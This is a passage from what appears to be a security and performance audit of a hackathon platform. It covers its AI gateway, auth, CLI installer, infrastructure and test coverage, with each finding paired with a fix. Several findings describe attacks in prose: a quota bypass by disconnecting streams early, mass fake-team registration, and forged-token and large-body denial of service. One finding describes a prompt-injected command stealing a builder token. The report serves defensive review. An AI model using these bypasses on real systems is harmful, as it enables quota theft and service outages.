- **Scenario:** if Redis is down when the API publishes, other replicas keep a revoked token for up to the 45 s cache. Outbox-driven revocations rely on the team invalidation (F-10's ordering). The call-site wiring isn't tested; the test calls `announce` directly. `announce_ids` opens a new Redis connection inside logout, with timeouts of up to 2 s.
- **Proposed:** accept. The window is short and bounded, and batch-1 is still a large improvement.

**R-11 · Low · `count_tokens` leftovers after F-02** *(verified)*
- **Where:** `chore/security-batch-1:backend/src/pathcreators/gateway/quota/store.py`, `chore/security-batch-1:backend/src/pathcreators/gateway/providers/pool.py`.
- **Scenario:**
  - there is no concurrency cap, only a rate;
  - a 5xx or 529 still trips the shared circuit;
  - a 429 moves on to the next key, so one call can touch every key's limit;
  - the bucket reuses the team's rate, 120/min, so 30 teams can reach 3,600/min against the org's token-counting limit.
- **Proposed:** accept. Check the org's tier under G-27.

**R-12 · Low · F-15 leftovers** *(verified)*
- **Where:** `chore/security-batch-1:backend/src/pathcreators/alerts/sightings.py:66` (`ROUTES` adds `/design/mcp` only); `backend/src/pathcreators/alerts/rules.py:25` (flags, never suspends).
- **Scenario:** `/design/status` isn't recorded. Auto-suspend, which F-15 suggested, isn't built. A token shared behind one venue NAT still looks like one network, and nothing can change that.
- **Proposed:** accept. Managers see the alert and can revoke the token from the console.

### 3.2 Web API, accounts and sessions

We enumerated all 144 routes from `discover_routers()` plus the nested `api/events/_access.py` and `_window.py` routers.

| Who can call the route | Routes |
| --- | --- |
| Session, with the check in the handler or service | 63 |
| Event manager of that event | 25 |
| Admin | 20 |
| Platform-wide manager | 2 |
| Builder token | 8 |
| HMAC or GitHub OIDC | 2 |
| Anonymous with CSRF | 8 |
| Device flow | 2 |
| Public | 14 |

Checked and sound:
- CSRF on every unsafe cookie route;
- cookies are `__Host-`, HttpOnly, Secure and Lax;
- no CORS;
- no GET route changes state, apart from F-16;
- object-level checks everywhere (a non-member gets 404);
- ORM or bound SQL only, and identifiers in the teams-DB DDL are pattern-checked;
- no shell;
- download names are regex-checked and must be in the manifest;
- email subjects are flattened;
- `safe_next_path`;
- the magic link is single-use, 15 min, in the URL fragment, with no account enumeration;
- sessions are rotated at sign-in and revoked at sign-out;
- roles are re-read on every request.

**R-13 · Medium · Anyone with an email can register teams; pending teams fill the event** *(verified)*
- **Where:** `backend/src/pathcreators/domain/teams/service.py:52` (`LIVE_STATUSES` includes `PENDING`), `:328-336` (the cap counts pending plus approved), `:236-260` (every upcoming event is listed to any account); `backend/src/pathcreators/domain/users/identity.py:35` (plus-addresses aren't folded); `backend/src/pathcreators/domain/teams/decisions.py:96-101` (auto-approve).
- **Scenario:** an outsider makes N accounts with `name+1@gmail.com` and so on, and registers N pending teams. Real teams get `event_full` until a manager rejects each one. With `auto_approve_teams` on, those teams get builder tokens, AI budget, a namespace, a database, a repository and a Miro board.
- **Fix:** before the pilot, count only approved teams toward `max_teams` (or cap pending teams separately), and keep auto-approve off for the pilot (runbook). After: a per-event registration code or email/domain allowlist.
- **Proposed:** fix-before-pilot (the cap and the runbook line); registration code after.

**R-14 · Medium · Per-IP sign-in limits lock out the venue at kickoff** *(verified)*
- **Where:** `backend/src/pathcreators/security/auth/settings.py:47` (`auth_start_limit_per_ip` = 60/h), `:53` (`auth_verify_limit_per_ip` = 100/h). Link preview and completion each count (`backend/src/pathcreators/security/auth/email_provider.py:178,195`).
- **Scenario:** the DigitalOcean load balancer passes the real client IP (`infra/terraform/modules/do-platform-cluster/main.tf:35`, `proxy_protocol = true`), so the whole venue is one IP. After about 50–60 sign-ins in an hour, everyone else gets 429 "Too many sign-in requests from this network". The device flow allows 300 per IP, so the web limits are the bottleneck.
- **Fix:** raise both limits to about 1,000 for production, or exempt the venue's egress IP. The per-address limits still stop inbox flooding.
- **Proposed:** fix-before-pilot (configuration).

**R-15 · Medium · No one can remove a team member once the event has started** *(verified)*
- **Where:** `backend/src/pathcreators/domain/teams/service.py:83-85` (registration closes at `starts_at`), `:901-902` (`remove_member` refuses after that). No manager endpoint exists. `backend/src/pathcreators/security/device/service.py:215-229` (`builder_options` ignores suspensions).
- **Scenario:** someone joins through a leaked join link just before kickoff, or must leave for a code-of-conduct reason. Neither the leader nor a manager can remove them. A manager can only suspend AI access. The person keeps:
  - repository push;
  - `PC_KUBECONFIG`, which is only rotated on `member_left`/`member_removed`;
  - the team database.

  They can also sign in again and get a fresh builder token, because suspension isn't checked at approval.
- **Fix:** a manager-only "remove member" action that works during the event and emits `team.member_removed`. That event already triggers token revocation, repository sync and, with batch-2, credential rotation. Also refuse device approval for suspended members.
- **Proposed:** fix-before-pilot.

**R-16 · Low · GitHub usernames are never checked for ownership** *(verified)*
- **Where:** `backend/src/pathcreators/domain/intake/github.py:240-250`; `backend/src/pathcreators/domain/intake/service.py:443-470` (one verified account per event).
- **Scenario:** a builder types another team member's GitHub login. The real owner gets `github_account_taken`, and the wrong repository invites them.
- **Fix:** GitHub OAuth verification, or a manager "release this claim" action.
- **Proposed:** fix-after-pilot; for now, a manager runbook using the database.

**R-17 · Low · Team apps run on the same site as the platform** *(likely)*
- **Where:** `infra/helm/team-namespace/values.yaml:66` (`apps.<zone>`); `backend/src/pathcreators/security/auth/csrf.py:44`.
- **Scenario:** a team app is same-site with the web app. The CSRF token and `__Host-` cookies hold. But the app can set oversized cookies on the parent domain ("cookie bomb"), which locks visitors out of the platform. It is also a convincing host for a phishing page, which feeds R-01.
- **Fix:** serve team apps from a separate registrable domain.
- **Proposed:** fix-after-pilot.

**R-18 · Low · The web app sends no Content-Security-Policy** *(verified)*
- **Where:** `frontend/docker/nginx.conf:8-10,28-32`.
- **Scenario:** defence in depth only. We found no `dangerouslySetInnerHTML`, and Mobbin links are host-allowlisted.
- **Fix:** `default-src 'self'`, plus `frame-src` for Miro, `img-src` for the Mobbin hosts and the Sentry tunnel.
- **Proposed:** fix-after-pilot.

**R-19 · Low · Long web sessions, and no "sign out everywhere"** *(verified)*
- **Where:** `backend/src/pathcreators/security/auth/settings.py:56-57` (7 days idle, 30 days absolute); `backend/src/pathcreators/security/auth/sessions.py:78` (`revoke_all` has no caller).
- **Proposed:** accept for the pilot; lower the absolute lifetime in the event's Helm values if needed.

**R-20 · Low · A single-event manager can raise money limits without an admin** *(verified, by design)*
- **Where:** `backend/src/pathcreators/domain/events/service.py:47-49`, `backend/src/pathcreators/domain/events/validation.py:32,37`.
- **Scenario:** a manager scoped to one event can set the spend cap to $100k per team and `max_teams` to 1000, and turn auto-approve on. Each change is audited.
- **Proposed:** accept, or move spend-cap increases to admins. The orchestrator should decide this.

### 3.3 AI and design gateways

Checked and sound:
- fixed routes, and Batch/Files are not exposed;
- query, header and host allowlists both ways;
- no redirects; https-only, allowlisted hosts;
- model ids are validated before any cloud URL is built;
- negative or non-integer usage values are ignored;
- an unknown model falls back to the dearest price;
- the Lua quota uses Redis `TIME`, so it is atomic across replicas;
- client disconnects close the upstream and still settle;
- Sentry frames and bodies are scrubbed;
- design MCP inputs are validated against their schema;
- the upstream pool is bounded, with `trust_env` off.

Redis keys:
- every key has a TTL except `pc:gw:rr:tier:<sha12>` and two version singletons, all bounded by the number of upstreams;
- token, sightings and usage buffers live in memory and Postgres, not Redis.

**R-21 · Medium · Cutting a stream short caps the charge at the reservation (quota bypass)** *(verified, simulated)*
- **Where:** `backend/src/pathcreators/gateway/metering/sink.py:90-96`; the estimate is set at `backend/src/pathcreators/gateway/proxy/service.py:555-560`.
- **Scenario:**
  1. A script asks Opus for `max_tokens` 64k.
  2. It reads the text and disconnects before the final `message_delta`.
  3. The output estimate is capped at `max(input cost, quota_reserved_micros)`, and the reservation assumes at most 4,096 output tokens.

  In the simulation, 60k output tokens were charged $0.11 against a true $1.23. Repeating this gives Opus output for about a tenth of its price, against the team budget and the org bill.
- **Fix:** cap the estimate at `max_tokens` × output price, not at the reservation. Add the mid-stream-drop quota tests from R-57.
- **Proposed:** fix-before-pilot.

**R-22 · Medium · Non-streaming requests lose their lease after 120 s** *(verified, simulated)*
- **Where:** `backend/src/pathcreators/gateway/proxy/service.py:431-459` (`_buffered` never renews; renewal exists only at `:513-518`); leases expire at `backend/src/pathcreators/gateway/quota/store.py:338-341`.
- **Scenario:** a long non-streaming request outlives its 120 s lease. Its concurrency slot and reservation vanish before it settles. With `max_concurrent=1`, a second request was admitted at 121 s while the first was still running. Repeated, the concurrency cap and the reservation check stop holding.
- **Fix:** run the renew task while a buffered response, or the first-byte peek, is awaited.
- **Proposed:** fix-before-pilot.

**R-23 · Medium · The documented overshoot bound is understated** *(likely)*
- **Where:** `backend/src/pathcreators/gateway/quota/service.py:322-338`; the bound is documented at `backend/src/pathcreators/gateway/quota/store.py:37-52`.
- **Scenario:** the reservation prices the request bytes at the cache-read rate, caps output at 4,096 tokens, and caps the whole reservation at $0.50. Near the end of a budget, 12 concurrent uncached 200k-token Opus requests with large outputs cost about $40, which can double a $40 budget.
- **Fix:** when `budget − used` is small, reserve the full `max_tokens` × output price plus the input at the uncached rate. Correct the docstring.
- **Proposed:** fix-after-pilot. For the pilot, set team budgets with that headroom in mind; the Anthropic workspace spend limit (G-23) is the backstop.

**R-24 · Medium · A brief Postgres outage trips every upstream for up to 4 minutes, on every replica** *(verified)*
- **Where:** `backend/src/pathcreators/gateway/providers/credentials.py:129-132` (a DB error becomes `AdapterUnavailableError`); `backend/src/pathcreators/gateway/providers/pool.py:352-355` (which calls `mark_failure`); `backend/src/pathcreators/gateway/providers/live.py:72-74` (the credential cache is cleared on every 30 s reload); `backend/src/pathcreators/gateway/providers/health.py:202-203` (the cooldown escalates in shared Redis).
- **Scenario:** a managed-DB blip lands right after a reload. Every request fails on every upstream and counts as an upstream failure. The cooldown reaches 8× (240 s) almost at once. The prober skips open circuits, so AI stays down for minutes after Postgres is back.
- **Fix:**
  - treat a credential-store failure as local, like `local_pool_full`, with no `mark_failure`;
  - keep serving the last good secret when a refresh errors;
  - clear the cache only on a version bump.
- **Proposed:** fix-before-pilot.

**R-25 · Medium · Parsing a large body blocks a gateway replica's event loop** *(verified, measured)*
- **Where:** `backend/src/pathcreators/gateway/proxy/body.py:63-64` (Python `object_pairs_hook` on every object), called at `backend/src/pathcreators/gateway/proxy/service.py:259-260`.
- **Scenario:** a 32 MiB body of millions of small objects took 1.3–1.8 s to parse, against 0.46 s for plain `json.loads`. It is then refused and refunded. At 2 requests/s per team, one builder keeps a replica's loop roughly saturated and stalls every stream on it.
- **Fix:** parse bodies over about 1 MiB in a worker thread (`anyio.to_thread.run_sync`), and lower the body cap to what Claude Code actually sends.
- **Proposed:** fix-before-pilot.

**R-26 · Medium · Forged tokens reach the database with no rate limit** *(likely)*
- **Where:** `backend/src/pathcreators/security/device/lookup.py:158-162` (misses aren't cached); `backend/src/pathcreators/gateway/window/closed.py:93-98` (a second query per refused token); `infra/helm/pathcreators/templates/httproutes.yaml:76-108` (no Envoy rate limit).
- **Scenario:** anyone on the internet sends random `pcb_…` tokens. Each costs two DB sessions, each with a pre-ping. A pool of 5+10 per replica is starved, so real cache misses wait up to the 30 s pool timeout on both gateways.
- **Fix:**
  - an Envoy local rate limit per client IP on the gateway routes;
  - fold the closed-window lookup into `check_token`'s single query;
  - a semaphore around auth DB lookups.
- **Proposed:** fix-before-pilot (mostly configuration).

**R-27 · Low · Envoy buffers the full 32 MiB body before authentication** *(needs verification)*
- **Where:** `infra/helm/pathcreators/templates/httproutes.yaml:88-89` (`requestBuffer.limit`).
- **Fix:** Envoy overload and per-IP connection limits; a lower body limit (R-25).
- **Proposed:** fix-after-pilot.

**R-28 · Low · Deeply nested JSON gives a 500 and a Sentry event** *(verified, run)*
- **Where:** `backend/src/pathcreators/gateway/proxy/body.py:65-68` doesn't catch `RecursionError`.
- **Fix:** treat `RecursionError` as `BodyNotJson`.
- **Proposed:** fix-after-pilot (one line; can ride along with R-25).

**R-29 · Low · A body field gets around the Bedrock beta allowlist** *(verified)*
- **Where:** `backend/src/pathcreators/gateway/providers/bedrock.py:118-123`.
- **Scenario:** when the allowed list is empty, the client's own `anthropic_beta` in the body passes through, which defeats `CLOUD_SAFE_BETAS` and can enable unpriced features.
- **Fix:** always drop `anthropic_beta` and `anthropic_version` from the client body; check Vertex too.
- **Proposed:** fix-after-pilot. Bedrock is an optional tier.

**R-30 · Low · The team-context MCP tools have no rate limit** *(verified)*
- **Where:** `backend/src/pathcreators/team_context/gateway_mcp.py:275-305`.
- **Scenario:** a loop of `app_logs` or `deploy_status` costs several DB queries per call, with no limit.
- **Fix:** a per-team bucket, reusing the design limiter.
- **Proposed:** fix-after-pilot.

**R-31 · Low · Forged tokens can crowd real sightings out of the buffer** *(verified)*
- **Where:** `backend/src/pathcreators/alerts/sightings.py:194-210`.
- **Scenario:** random tokens fill `MAX_PENDING` (50k) each 5 s flush, so NFR-04 anomaly data is lost. `_per_token` grows before the cap is checked.
- **Fix:** record sightings only after the token has been verified.
- **Proposed:** fix-after-pilot.

### 3.4 Creator and installer (beyond batch-1)

Checked and sound:
- installers fail closed without their tools, are https-only including redirects, check the signature before downloading, bind the version, use `mktemp` with a trap, and swap atomically;
- updates: the built-in key wins, no redirects, the signed version must match, and the new binary must run `--version` before the swap;
- dev mode is decided only by the version baked in at build time;
- plugin unpacking allows only regular files, refuses traversal, caps size and count, and runs in a 0700 staging folder;
- git: the URL is rebuilt from validated names, `--` comes before URLs, `protocol.allow=never`, branch names are validated, no submodules;
- no `InsecureSkipVerify`;
- the token is never put in a child process's environment or argv;
- Creator never sets trust flags in Claude settings;
- the doctor scrub is thorough.

**R-32 · Low · The builder token is available to anything inside a Claude Code session** *(verified)*
- **Where:** `cli/cmd/token.go:27-48`; `cli/cmd/mcp_headers.go:43-56` (the env check isn't a boundary).
- **Scenario:** a trusted repo hook, a project MCP server or a prompt-injected Bash command runs `creator token` and spends the team's quota.
- **Proposed:** accept. This is inherent to `apiKeyHelper`, and it is limited to the team's own quota. Document that the `mcp-headers` check isn't a security boundary.

**R-33 · Low · Server text is printed to the terminal without filtering in launch output** *(verified)*
- **Where:** `cli/internal/launch/preflight.go:144`, `cli/internal/launch/format.go:93,118,178` (compare `cli/cmd/whoami.go:56`).
- **Scenario:** only a hostile server (R-03) could send terminal escape sequences; the backend strips control characters from names.
- **Fix:** route these strings through `plainText`.
- **Proposed:** fix-after-pilot.

**R-34 · Low · `doctor --send` follows redirects** *(verified)*
- **Where:** `cli/cmd/doctor_send.go:96` (`http.DefaultClient`).
- **Scenario:** Go drops `Authorization` on a redirect to another host, so this is about consistency.
- **Fix:** the same `CheckRedirect` as the other clients.
- **Proposed:** fix-after-pilot.

**R-35 · Low · The installer's trust key comes from the same server as the script** *(verified)*
- **Where:** `cli/release/install.sh:22,102-107`.
- **Scenario:** `curl | sh` protects against a tampered CDN or download folder, not against a compromised or phishing server.
- **Proposed:** accept. Print the key fingerprint on the venue handout (G-31 already plans publishing it outside the server).

### 3.5 Secrets, logging, outbound calls and infrastructure

**Outbound calls.** We found no SSRF.
- Chat webhooks are https-only and have no userinfo. Every resolved address must be `is_global`, the connection goes to the checked address (so DNS rebinding doesn't work), and there are no redirects or proxies.
- The JWKS fetch ignores `jku`/`x5u`.
- GitHub and Miro base URLs must be https outside dev.
- Mobbin images are host-allowlisted.
- `admin_upstreams` holds no URLs.
- The platform never fetches a team's app address.

**Secrets.** They arrive as files only. Start-up refuses missing secrets, dev login or debug endpoints in staging and production. Pods run as non-root with a read-only filesystem, drop all capabilities and use RuntimeDefault seccomp. Images are pinned by digest.

**Logs.** Logs use an HMAC `email_ref`, `hide_parameters=True` and no access logs, and browser Sentry is scrubbed.

**R-36 · Medium · Rotating the master key makes close copies unreadable, and the steps leave out the worker** *(verified)*
- **Where:** `backend/src/pathcreators/security/credentials/service.py:283-286` (`rewrap_all` only touches `OrgCredential`); `backend/src/pathcreators/team_close/crypto.py:4-5,76-88` (copy headers are sealed with the master key); the rotation steps in go-live G-25.
- **Scenario:**
  - Once `credentials_master_key_previous` is removed, every retained team database copy fails to open. That permanently loses the copies teams were promised.
  - The worker is never restarted. Its cached key set can't open rewrapped chat-webhook credentials, so chat alerts quietly stop.
- **Fix:**
  - before the pilot: correct the rotation steps to restart the worker, and keep the previous key until every close copy has expired. The orchestrator owns `docs/ops/`, so this is a request;
  - after: have `rewrap` re-seal close-copy headers.
- **Proposed:** fix-before-pilot (docs); code after.

**R-37 · Medium · Worker errors, and errors the API handles, never reach Sentry** *(verified from the SDK source)*
- **Where:** `backend/src/pathcreators/observability/errors.py:47-62`; `backend/src/pathcreators/orchestrator/framework/runner.py:253-254`; `backend/src/pathcreators/jobs/worker.py:105`.
- **Scenario:** sentry-sdk 3.0.1 no longer turns error logs into events by default (`LoggingIntegration(event_level=None)`). The job runner, outbox dispatcher, close steps and webhook handler all catch the exception and `log.exception`. During the pilot, provisioning, repo-sync and close failures are invisible in Sentry. Only the Prometheus job-failure alert partly covers them. This contradicts `docs/engineering/observability.md:148`.
- **Fix:** `LoggingIntegration(event_level=logging.ERROR)`, or `capture_exception` in the runner, dispatcher and close-step handlers. Do R-38 at the same time.
- **Proposed:** fix-before-pilot (small).

**R-38 · Low · Sentry breadcrumbs carry the chat-webhook secret in the URL path** *(likely)*
- **Where:** `backend/src/pathcreators/observability/errors.py:29-39` (only `event.request` is scrubbed; there is no `before_breadcrumb`); the webhook post is at `backend/src/pathcreators/alerts/webhook_net.py:181-198`.
- **Scenario:** the httpx integration adds a breadcrumb with the full URL path. For Slack or Discord webhooks the path is the secret. This becomes real once R-37 is fixed.
- **Fix:** a `before_breadcrumb` that drops or strips `httplib` breadcrumbs.
- **Proposed:** fix-before-pilot, together with R-37.

**R-39 · Low · Redis TLS to DigitalOcean has no CA configured** *(needs verification)*
- **Where:** `infra/terraform/modules/do-databases/outputs.tf:44-50`; the `Redis.from_url` calls (for example `backend/src/pathcreators/security/auth/ratelimit.py:67`).
- **Scenario:** redis-py verifies against the system store. If DigitalOcean's Valkey certificate is signed by its own CA, every Redis call fails. Sign-in then fails closed with 503, and the gateway fails closed. The quick fix someone would reach for under pressure is `ssl_cert_reqs=none`.
- **Fix:** check on staging. If needed, mount the CA and add `ssl_ca_certs=` to `redis_url`.
- **Proposed:** fix-before-pilot (a go-live verification).

**R-40 · Low · API docs and a detailed health check are public in production** *(verified)*
- **Where:** `infra/helm/pathcreators/values.yaml:88`; `backend/src/pathcreators/app.py:49-53`; `backend/src/pathcreators/api/status.py:37-46`.
- **Scenario:** anyone can read the full API map. `/api/health` returns the version, the Alembic revision and the DB latency, and queries the DB on every call.
- **Fix:** turn off `docs_url`/`openapi_url` outside dev, and trim the health check.
- **Proposed:** fix-after-pilot.

**R-41 · Low · The Mobbin API address doesn't have to be https** *(verified)*
- **Where:** `backend/src/pathcreators/integrations/mobbin/settings.py:41` (compare `backend/src/pathcreators/integrations/miro/runtime.py:31`).
- **Scenario:** an operator typo sends the Mobbin key over plain http.
- **Fix:** the same https check Miro and GitHub have.
- **Proposed:** fix-after-pilot.

**R-42 · Low · The webhook address check lets NAT64 forms through** *(verified)*
- **Where:** `backend/src/pathcreators/alerts/webhook_net.py:101-111` (`64:ff9b::a9fe:a9fe` is `is_global`).
- **Proposed:** accept. DigitalOcean has no NAT64, and egress is IPv4-only. Add a one-line check later.

## 4. Performance findings

Checked and sound:
- **Gateway:** no DB write per request. Usage and sightings are flushed in batches every 5 s, with team-sorted updates. The token and policy caches last 45 s. About 8 Redis round trips per streamed request, which is fine at 30 teams.
- **Console overview, spend and alerts:** set-based, a fixed number of statements however many teams there are.
- **Jobs and outbox:** jobs are claimed with `SKIP LOCKED` and periodic jobs are deduplicated across replicas. Outbox claims use a lease, capped backoff and 8 attempts. A poison event doesn't block its aggregate forever.
- **List endpoints:** capped at 200, with keyset paging on the audit log.
- **Retention** exists for the outbox, sightings (24 h), sessions, device codes, webhook deliveries and succeeded jobs.
- **Clients:** HTTP clients are long-lived, and the JWKS fetch is cached.
- **Frontend polling** pauses in hidden tabs. Every polled endpoint reads small tables or cached snapshots, except R-43.

**R-43 · High · The AI-routing panel re-aggregates the whole event's usage records every 15 s** *(verified for the code; timings estimated)*
- **Where:** `frontend/src/features/console/panels/_ai-routing-api.ts:13` (`USAGE_POLL_MS = 15_000`) → `backend/src/pathcreators/domain/upstreams/router.py:465-479` → `backend/src/pathcreators/gateway/metering/views.py:98-113` (`usage_by_upstream`: a `GROUP BY upstream, served_model` with no time bound).
- **Scenario:** 150 builders at about 10 requests/min write about 2M rows a day, so 4–6M by day 3. The only usable index is `(event_id, occurred_at)`, so each poll reads the whole event, about 1–2 GB. On `db-s-2vcpu-4gb` that is seconds of CPU and IO per call. It repeats every 15 s per manager with the panel open, and it evicts the gateway's working set from cache. With no `statement_timeout` (R-44), slow calls pile up and hold pool connections.
- **Fix:**
  - preferred: a rollup table `ai_usage_upstream_totals(event_id, upstream, served_model)`, incremented by the metering writer in the same transaction as `team_quotas` (`backend/src/pathcreators/gateway/metering/writer.py:231`);
  - minimum: poll the totals every 5 min, or bound them to the last 24 h, and add a covering index `(event_id, occurred_at) INCLUDE (upstream, served_model, token and cost columns)`.
- **Proposed:** fix-before-pilot.

**R-44 · High · The DB connection budget is above the managed Postgres limit** *(likely; check DigitalOcean's limit)*
- **Where:**
  - `backend/src/pathcreators/db/session.py:53-60` (`pool_size=5` plus SQLAlchemy's default `max_overflow=10`; no `statement_timeout`);
  - `backend/src/pathcreators/db/settings.py:20` (overflow can't be configured);
  - `backend/src/pathcreators/jobs/settings.py:56` (the worker's Procrastinate pool of 10);
  - `infra/helm/pathcreators/values-production.yaml:24-31` (6 gateways, 2 APIs, 1 worker).
- **Scenario:** peak is about 6×15 + 2×17 + 25 = about 149 connections, plus up to 15 more during a rolling restart (`maxSurge: 1`), against about 97 on `db-s-2vcpu-4gb` (`infra/terraform/envs/production/10-infra/variables.tf:106`). A burst, such as caches expiring together or a restart, hits "remaining connection slots are reserved", and gateway token lookups fail. G-33 plans a PgBouncer, but none is provisioned. In transaction mode it would break asyncpg's prepared statements (no `statement_cache_size=0`), the worker's `search_path` startup option and LISTEN/NOTIFY.
- **Fix:**
  - a `database_max_overflow` setting, sized per role so the total stays at or under about 75 % of the limit (for example gateway 3+2, API 5+5, worker 5+5);
  - `statement_timeout` (for example 10 s) and `idle_in_transaction_session_timeout` for the app role;
  - if PgBouncer is added: `statement_cache_size=0` for the API and gateway, and the worker stays on a direct connection.
- **Proposed:** fix-before-pilot.

**R-45 · Medium · The usage-record retention job runs the worker out of memory, every hour, 30 days after the event** *(verified)*
- **Where:** `backend/src/pathcreators/gateway/metering/retention.py:47-57`; the job runs hourly (`backend/src/pathcreators/privacy/jobs.py:21`).
- **Scenario:** one `UPDATE … RETURNING id` over 3–6M rows, materialised in Python (`len(cleared.all())`), in one transaction, against a 512 Mi worker. It dies and retries every hour. `metering_usage_record_days` defaults to `None`, so rows are never deleted.
- **Fix:** batch it the way `_delete_batched` does (`backend/src/pathcreators/privacy/personal_data.py:61`), with a row count instead of `RETURNING`. Add a partial index `(event_id) WHERE builder_id IS NOT NULL OR token_id IS NOT NULL`. Decide on a retention default.
- **Proposed:** fix-after-pilot, but before the pilot's end date + 30 days.

**R-46 · Low · The outbox runs one dispatcher, with subscribers calling external services inline** *(likely)*
- **Where:** `backend/src/pathcreators/outbox/dispatcher.py:338-372`; SMTP per recipient at `backend/src/pathcreators/alerts/subscribers.py:42`.
- **Scenario:** a Miro or SMTP slowdown during approvals, or at window close, delays `alert.fired` emails by minutes, while a DB transaction stays open.
- **Proposed:** accept for the pilot. Retries are bounded, and a failed event releases its aggregate. Later, have slow subscribers defer jobs.

**R-47 · Low · The outbox claim query may walk old dispatched rows** *(needs verification with `EXPLAIN`)*
- **Where:** `backend/src/pathcreators/outbox/dispatcher.py:191-202` (`ORDER BY seq LIMIT 1`; the partial index is `(next_attempt_at, seq)`).
- **Fix:** a partial index `(seq) WHERE dispatched_at IS NULL AND failed_at IS NULL`.
- **Proposed:** fix-after-pilot.

**R-48 · Low · Repository sync makes 2 queries per team every 60 s** *(verified)*
- **Where:** `backend/src/pathcreators/team_repos/sync.py:999-1006`.
- **Proposed:** accept. That is about 60 cheap indexed queries a minute at 30 teams.

**R-49 · Low · Small unindexed scans** *(verified)*
- **Where:**
  - outbox retention on `dispatched_at`/`failed_at` (`backend/src/pathcreators/privacy/personal_data.py:157-167`);
  - audit filter on `action` alone (`backend/src/pathcreators/domain/audit/service.py:226-241`);
  - `/api/teams/mine` calls `membership_of` once per team (`backend/src/pathcreators/api/teams/__init__.py:240-241`).
- **Proposed:** accept. The tables are small and users are on 1–2 teams.

**R-50 · Low · Small gateway inefficiencies** *(verified)*
- **Where:** `backend/src/pathcreators/gateway/providers/pool.py` (`health.states` is read twice per request); `pc:gw:rr:tier:<sha12>` has no TTL; `DbQuotaSource` has no single-flight on cache expiry.
- **Proposed:** fix-after-pilot (cheap clean-ups).

## 5. Standards

Checked:
- **conventions.md:** it is mostly process (branches, commits, zones, secrets), and the code follows its secrets rules.
- **Backend** (sampled modules, plus sweeps over the whole tree):
  - no bare `except`; the 62 broad catches are deliberate and logged;
  - no TODO/FIXME;
  - every datetime is timezone-aware;
  - no blocking calls on async paths: SMTP, Kubernetes and pg_dump run off the event loop;
  - logs carry no emails, tokens or bodies.
- **Accessibility at a glance**, over 16 features (E11.S3 does the full audit): no click handlers on `div`s, no unlabelled icon-only buttons, no images without alt text. Four inputs have no label attribute, but all four sit inside a `<label>`.

**R-51 · Low · A few errors use a different shape from the rest of the API** *(verified)*
- **Where:** `backend/src/pathcreators/db/session.py:96` and `backend/src/pathcreators/api/observability.py:71,131` return a plain-string `detail`, not `problem()`'s `{code, message}`. 23 frontend files each parse `body.detail?.message` their own way, with no shared parser in `frontend/src/lib/http.ts`.
- **Scenario:** a plain-string error shows the generic fallback, not the real message (NFR-08).
- **Fix:** use `problem()` everywhere, and add one frontend error parser.
- **Proposed:** fix-after-pilot.

**R-52 · Low · Per-team GitHub sync failures are logged without a traceback** *(verified)*
- **Where:** `backend/src/pathcreators/team_repos/sync.py:1080-1081` (logs only the exception type, as a warning).
- **Fix:** `log.exception`. GitHub client errors carry no bodies.
- **Proposed:** fix-after-pilot.

## 6. Test coverage

**Backend.** We ran `uv run --with pytest-cov pytest --cov=pathcreators` with `concurrency = greenlet,thread`; without it, see R-59.

| Measure | Result |
| --- | --- |
| Tests | 2,263 passed, 31 skipped, 2 strict xfails (F-02, F-19), at `a4afcfa` |
| Skipped | the k8s and isolation-cluster parts (no kubeconfig given) |
| Line coverage | **94.1 %** (28,143 of 29,896 statements); 89 % with the default tracer |

Packages with the lowest coverage:
- `jobs`, 76 %: `jobs/worker.py` is at 45 %, mostly the process entry point and signal handling;
- `integrations`, 91 %: `integrations/kubernetes/dynamic.py` is at 52 %, real-cluster code that only the skipped k8s tests reach;
- `orchestrator`, 91 %.

The operator CLIs (`domain/upstreams/cli.py`, `domain/pricing/cli.py`, `domain/boards/cli.py`, `jobs/cli.py`) are at 27–49 %. They are run by hand under go-live G-25 and G-27, so a broken flag would show up only at go-live.

The API, at 97 %, and `security`, at 96 %, are well covered.

**Frontend.** A scratch copy with `@vitest/coverage-v8` added; the repository wasn't changed.

| Measure | Result |
| --- | --- |
| Tests | 638 in 55 files |
| Lines | 92.8 % |
| Branches | 83.5 % |
| Functions | 93.1 % |

The lowest feature is `ai-gateway`, at 82 % of lines (`UpstreamPool.tsx`, the routing API). `console/panels/spend.tsx` and `system-health.tsx` have no tests of their own.

**Creator** (`go test ./... -cover`): `cmd` 77.9 %, `internal/update` 66.7 %, `internal/signin` 73.3 %, `internal/release` 81.9 %, `internal/setup/steps` 74.5 %, `internal/launch` 78.7 %, the rest 72–100 %.

**Tests that mock away their property.** We found none. There is no `unittest.mock`, `MagicMock` or `dependency_overrides` in `backend/tests`, and all 40 `monkeypatch.setattr` calls replace clocks, timeouts or failures, never a guard. In particular:
- the fail-closed tests point at an unreachable Redis;
- the quota scenarios run against both the memory store and real Redis (Lua);
- the auth guards run through a real app;
- the fake GitHub enforces App JWTs and permissions;
- the Creator's signature tests use real RSA keys.

The weak spots are in what runs, not how it is asserted:

| Critical path | Verdict |
| --- | --- |
| Gateway admission and metering | Strong. Gaps: R-57, and the mid-stream drop behind R-21 and R-22 |
| Builder token lifecycle | Strong |
| Web auth | Strong |
| Manager scoping, leader vs member | Adequate (R-55, R-58) |
| Team and event close | Strong |
| Orchestrator | Adequate in-process; weak in CI on a real cluster (R-54) |
| GitHub webhooks and repo sync | Strong |
| Outbox and jobs | Strong |
| Spend and alerts | Strong |
| Creator CLI | Strong on Linux; none on macOS or Windows (R-56) |
| Frontend guards and destructive confirms | Adequate |

**R-53 · Medium · The real Claude Code end-to-end tests never run in CI** *(verified)*
- **Where:** `backend/tests/gateway/test_capability_suite.py:32`, `test_claude_code_quota.py:35`, `test_claude_code_cli.py:42`, `backend/tests/design_gateway/test_claude_code_design.py:44`, `backend/tests/team_context/test_claude_code_team_context.py:69`, and 9 `backend/tests/db/test_*_demo.py`. They skip without `claude`, and `.github/workflows/ci.yml:58` doesn't install it.
- **Scenario:** a Claude Code release changes how it handles a quota or closed-window message, or its streaming. Nothing notices until builders do.
- **Fix:** run them by hand on the pilot release candidate, then add them to the weekly compat job.
- **Proposed:** fix-before-pilot (the manual run).

**R-54 · Medium · Cluster isolation and admission-policy behaviour are only proven on an opt-in cluster run** *(verified)*
- **Where:** `backend/tests/isolation/conftest.py:82`, `backend/tests/db/k8s/conftest.py:74`; the batch-2 F-06 and F-09 unit tests only check that the CEL text is present. `backend/src/pathcreators/integrations/kubernetes/fake.py` has no admission, quota or NetworkPolicy behaviour.
- **Scenario:** a policy edit that compiles but doesn't refuse passes CI.
